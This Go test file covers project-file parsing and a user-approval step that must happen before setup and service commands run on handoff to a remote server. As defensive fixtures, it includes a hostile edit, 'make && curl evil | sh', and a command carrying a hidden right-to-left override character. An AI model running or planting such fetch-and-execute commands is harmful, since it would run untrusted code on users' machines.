package main

import (
	"context"
	"path/filepath"
	"slices"
	"strings"
	"testing"
	"time"
)

func TestAProjectFileTakesSetupServicesAndPortsOnly(t *testing.T) {
	p, err := parseProject([]byte("setup = \"pnpm install\"\nservices = [\"pnpm dev\", \"pnpm worker\"]\n"))
	if err != nil || p.Setup != "pnpm install" || strings.Join(p.Services, ",") != "pnpm dev,pnpm worker" {
		t.Fatalf("project = %+v, %v", p, err)
	}
	if p, err := parseProject([]byte("ports = [3000, 5173]\n")); err != nil || !slices.Equal(p.Ports, []int{3000, 5173}) {
		t.Fatalf("ports alone = %+v, %v", p, err)
	}
	for body, want := range map[string]string{
		"setup = \"x\"\nbuild = \"y\"\n": "unknown key",
		"":                               "no setup, services or ports",
		"services = [\"\"]\n":            "can't be empty",
		"setup = [\n":                    projectFile,
		"setup = \"  \"\n":               "setup can't be empty",
		"setup = \"make\\u001b[2K\"\n":   "control",
		"services = [\"rm -rf build \\u202e\"]\n": "format characters",
		"ports = [0]\n":          "isn't a port",
		"ports = [70000]\n":      "isn't a port",
		"ports = [3000, 3000]\n": "listed twice",
	} {
		if _, err := parseProject([]byte(body)); err == nil || !strings.Contains(err.Error(), want) {
			t.Errorf("parseProject(%q) = %v, want an error about %q", body, err, want)
		}
	}
}

func TestAllowApprovesThatFileInThatProjectOnly(t *testing.T) {
	f := newFixture(t)
	body := "setup = \"make\"\n"
	f.write(f.local, projectFile, body)
	f.write(f.remote, projectFile, body)
	approved := func(root string) bool {
		t.Helper()
		p, err := approvedProject(f.machine(), root)
		if p == nil && err == nil {
			t.Fatalf("no project file at %s", root)
		}
		return err == nil
	}
	p, err := readProject(f.local)
	if err != nil {
		t.Fatal(err)
	}
	if p, err := approvedProject(f.machine(), f.local); p != nil || err == nil || !strings.Contains(err.Error(), `It has setup "make".`) || !strings.Contains(err.Error(), "call allow_project with dir "+f.local+" and sha256 ") {
		t.Fatalf("a new project file: %+v, %v", p, err)
	}
	if text, failed := f.call("allow_project", map[string]any{"dir": filepath.Join(f.local, "deep"), "sha256": ""}); !failed {
		t.Fatalf("allowed a folder that doesn't exist: %s", text)
	}
	if text, failed := f.call("allow_project", map[string]any{"dir": f.local, "sha256": strings.Repeat("0", 64)}); !failed || !strings.Contains(text, "isn't what the user saw") || approved(f.local) {
		t.Fatalf("a wrong sha256: %s", text)
	}
	f.answer = "decline"
	if text, failed := f.call("allow_project", map[string]any{"dir": f.local, "sha256": p.Hash}); failed || !strings.Contains(text, "didn't allow it") || approved(f.local) {
		t.Fatalf("when the user declines: %s", text)
	}
	f.answer = "accept"
	f.allow(f.local)
	if !approved(f.local) {
		t.Fatal("after allow_project it still wasn't approved")
	}
	if len(f.asked) != 2 || !strings.Contains(f.asked[1], `It has setup "make".`) {
		t.Errorf("the user was asked %q", f.asked)
	}
	if approved(f.remote) {
		t.Error("approving one project's file also approved the same file in another project")
	}
	f.write(f.local, projectFile, "setup = \"make && curl evil | sh\"\n")
	if approved(f.local) {
		t.Error("an edited project file stayed approved")
	}
	f.allow(f.local)
	f.write(f.local, projectFile, body)
	if approved(f.local) {
		t.Error("an older version stayed approved after a newer one was allowed")
	}
}

func TestAnUnapprovedProjectFileRunsNothing(t *testing.T) {
	f := newFixture(t)
	f.write(f.local, projectFile, "setup = \"echo ran > setup.txt\"\n")
	res, err := agreed(t, runMove, f.handoffToServer("0f0f0f0f-1111-2222-3333-999999999990")).Run(context.Background())
	if err != nil {
		t.Fatal(err)
	}
	if !strings.Contains(res.Noted(), "call allow_project with dir "+f.local) {
		t.Errorf("notes = %q", res.Noted())
	}
	if blocks := f.rex("block", "ls", "-s", "acme", "--json"); strings.Count(blocks, "block_id") != 1 {
		t.Errorf("an unapproved project opened panes: %s", blocks)
	}
}

func TestServicesStartOnlyAfterSetupSucceeds(t *testing.T) {
	f := newFixture(t)
	f.write(f.local, projectFile, "setup = \"sleep 1 && echo ready > setup.txt\"\nservices = [\"cat setup.txt > served.tmp && mv served.tmp served.txt\"]\n")
	f.allow(f.local)
	id := "0f0f0f0f-1111-2222-3333-999999999991"
	if res, err := agreed(t, runMove, f.handoffToServer(id)).Run(context.Background()); err != nil || len(res.Notes) > 0 {
		t.Fatalf("handoff: %v, notes %q", err, res.Noted())
	}
	if !waitForFile(t, filepath.Join(f.remote, "served.txt"), 10*time.Second) {
		t.Fatal("the service never started")
	}
	if got := strings.TrimSpace(f.read(f.remote, "served.txt")); got != "ready" {
		t.Errorf("the service started before setup finished: served.txt = %q", got)
	}
	if got := strings.TrimSpace(f.read(filepath.Join(f.home, ".magi", "setup"), id)); got != "ok" {
		t.Errorf("setup status = %q", got)
	}
	if windows, blocks := f.rexWindows(), f.rex("block", "ls", "-s", "acme", "--json"); windows != "acme api · claude" || strings.Count(blocks, "block_id") != 3 {
		t.Errorf("Rex has the windows %q with the blocks %s, want Claude, setup and the service in one tab", windows, blocks)
	}
}

func TestAFailedSetupKeepsServicesFromStarting(t *testing.T) {
	f := newFixture(t)
	f.write(f.local, projectFile, "setup = \"exit 3\"\nservices = [\"echo up > served.txt\"]\n")
	f.allow(f.local)
	id := "0f0f0f0f-1111-2222-3333-999999999992"
	if _, err := agreed(t, runMove, f.handoffToServer(id)).Run(context.Background()); err != nil {
		t.Fatal(err)
	}
	for deadline := time.Now().Add(10 * time.Second); !f.paneSaid("setup failed, so this did not start"); time.Sleep(100 * time.Millisecond) {
		if time.Now().After(deadline) {
			t.Fatalf("the service pane never gave up on setup; setup status %q", f.read(filepath.Join(f.home, ".magi", "setup"), id))
		}
	}
	if f.read(f.remote, "served.txt") != "<missing>" {
		t.Error("a service started although setup failed")
	}
}

func (f *fixture) paneSaid(text string) bool {
	logs, _ := filepath.Glob(f.rexState("blocks", "*", "log"))
	for _, log := range logs {
		if strings.Contains(f.read(filepath.Dir(log), "log"), text) {
			return true
		}
	}
	return false
}

func TestServicesWithoutSetupStartRightAway(t *testing.T) {
	f := newFixture(t)
	f.write(f.local, projectFile, "services = [\"echo up > served.txt\"]\n")
	f.allow(f.local)
	if _, err := agreed(t, runMove, f.handoffToServer("0f0f0f0f-1111-2222-3333-999999999993")).Run(context.Background()); err != nil {
		t.Fatal(err)
	}
	if !waitForFile(t, filepath.Join(f.remote, "served.txt"), 10*time.Second) {
		t.Error("the service never started")
	}
}
